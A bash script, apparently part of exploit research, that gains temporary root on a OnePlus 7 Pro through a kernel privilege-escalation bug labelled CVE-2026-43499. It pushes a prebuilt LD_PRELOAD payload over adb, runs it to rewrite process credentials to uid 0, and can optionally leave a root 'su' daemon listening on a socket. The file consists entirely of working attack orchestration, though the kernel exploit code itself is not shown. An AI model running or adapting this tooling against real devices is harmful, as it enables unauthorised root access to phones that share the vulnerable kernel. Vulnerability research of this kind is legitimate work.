#!/usr/bin/env bash
# Temporary root on OnePlus 7 Pro (GM1910, 4.14.190-perf+ / SM8150)
# via CVE-2026-43499 (PI-futex proxy-lock rollback) + sigreturn vregs
# overlay + parked select() fops table, then a cred rewrite.
#
#   ./run-root.sh                 # single attached device
#   ./run-root.sh -s <serial>     # choose a device
#   ./run-root.sh -d              # start the userspace su daemon
#   ./run-root.sh -k              # keep the pushed payload on the device
#   ./run-root.sh -h              # help
#
# The exploit only rewrites this process's cred; SELinux stays enforcing.
# A reboot clears the temporary root.
set -euo pipefail

norm() { printf '%s' "$1" | tr '\\' '/'; }
self=$(norm "$0")
case "$self" in
    /*) ;;
    *) self="$(norm "$PWD")/$self" ;;
esac
ROOT=$(dirname "$self")
[ -f "$ROOT/run-root.sh" ] || { echo "cannot locate run-root.sh" >&2; exit 1; }
cd "$ROOT"

SERIAL=""
KEEP=0
DAEMON=0
while [ $# -gt 0 ]; do
    case "$1" in
        -s|--serial) SERIAL=${2:-}; [ -n "$SERIAL" ] || { echo "-s needs a value" >&2; exit 2; }; shift 2 ;;
        -d|--daemon) DAEMON=1; shift ;;
        -k|--keep) KEEP=1; shift ;;
        -h|--help)
            sed -n '2,17p' "$0" | sed 's/^# \{0,1\}//'
            exit 0 ;;
        *) echo "unknown option: $1 (try -h)" >&2; exit 2 ;;
    esac
done

DEV_TMP=${DEV_TMP:-/data/local/tmp}
BIN=${BIN:-research/cve-2026-43499/attempt/exploit/preload.so}
SU_BIN=${SU_BIN:-research/cve-2026-43499/attempt/exploit/su}
PAYLOAD=lspriv-root.so

step() { printf '==> %s\n' "$*"; }
ok()   { printf '  ok %s\n' "$*"; }
die()  { printf 'FAILED: %s\n' "$*" >&2; exit 1; }

[ -f "$BIN" ] || die "payload missing: $BIN (run make -C research/cve-2026-43499/attempt/exploit)"

ADB=(adb)
if [ -z "$SERIAL" ]; then
    count=$("${ADB[@]}" devices | awk 'NR>1 && $2=="device"{n++} END{print n+0}')
    [ "$count" = "1" ] || die "expected exactly one device (use -s <serial>)"
else
    ADB+=(-s "$SERIAL")
fi

step "device"
"${ADB[@]}" shell 'test "$(getprop sys.boot_completed)" = 1' || die "device not booted"
"${ADB[@]}" shell 'id' | sed 's/^/  /'
ok "boot completed"

step "push payload"
"${ADB[@]}" push "$BIN" "$DEV_TMP/$PAYLOAD" >/dev/null
ok "$DEV_TMP/$PAYLOAD"

if [ "$DAEMON" = 1 ]; then
    [ -f "$SU_BIN" ] || die "su binary missing: $SU_BIN (run make -C research/cve-2026-43499/attempt/exploit)"
    "${ADB[@]}" push "$SU_BIN" "$DEV_TMP/su" >/dev/null
    "${ADB[@]}" shell "chmod 755 $DEV_TMP/su" >/dev/null
    step "start userspace su daemon (the exploit roots the daemon process)"
    SOCK="$DEV_TMP/temp_su_$$.sock"
    "${ADB[@]}" shell "cd $DEV_TMP; rm -f temp_su*.sock su_daemon.log 2>/dev/null; LSPRIV_SU_SOCK=$SOCK LSPRIV_PERMISSIVE=1 LD_PRELOAD=./$PAYLOAD setsid ./su --daemon >./su_daemon.log 2>&1 < /dev/null &" || true
    ready=0
    for _ in $(seq 1 45); do
        if "${ADB[@]}" shell "cd $DEV_TMP && LSPRIV_SU_SOCK=$SOCK ./su -c id" 2>/dev/null | grep -q 'uid=0(root)'; then
            ready=1
            break
        fi
        sleep 4
    done
    if [ "$ready" != 1 ]; then
        "${ADB[@]}" shell "tail -5 $DEV_TMP/su_daemon.log" 2>/dev/null | sed 's/^/  /'
        die "su daemon did not answer"
    fi
    ok "su daemon answers as root"
    step "verify"
    "${ADB[@]}" shell "cd $DEV_TMP && LSPRIV_SU_SOCK=$SOCK ./su -c id" | sed 's/^/  /'
    "${ADB[@]}" shell 'p=$(pidof su); set -- $p; echo "daemon pid=$1 sid=$(cat /proc/$1/attr/current 2>/dev/null)"; getenforce' | sed 's/^/  /'
    ok "userspace su: $DEV_TMP/su -c '<cmd>' (session-scoped; reboot clears)"
    ok "socket: $SOCK"
    exit 0
fi

step "run exploit (about a minute; temporary root)"
out=$("${ADB[@]}" shell "cd $DEV_TMP && LD_PRELOAD=./$PAYLOAD id" 2>&1 || true)
printf '%s\n' "$out" | sed 's/^/  /'

printf '%s\n' "$out" | grep -q 'root child status=0' \
    || die "root chain did not complete (see the log above)"

step "verify"
"${ADB[@]}" shell 'getenforce' | sed 's/^/  selinux: /'
printf '%s\n' "$out" | grep -q 'uid=0 euid=0' || die "cred rewrite not confirmed"

if [ "$KEEP" = 0 ]; then
    step "cleanup"
    "${ADB[@]}" shell "rm -f $DEV_TMP/$PAYLOAD $DEV_TMP/log_*.txt" || true
    ok "payload removed"
fi

ok "temporary root; reboot to clear"
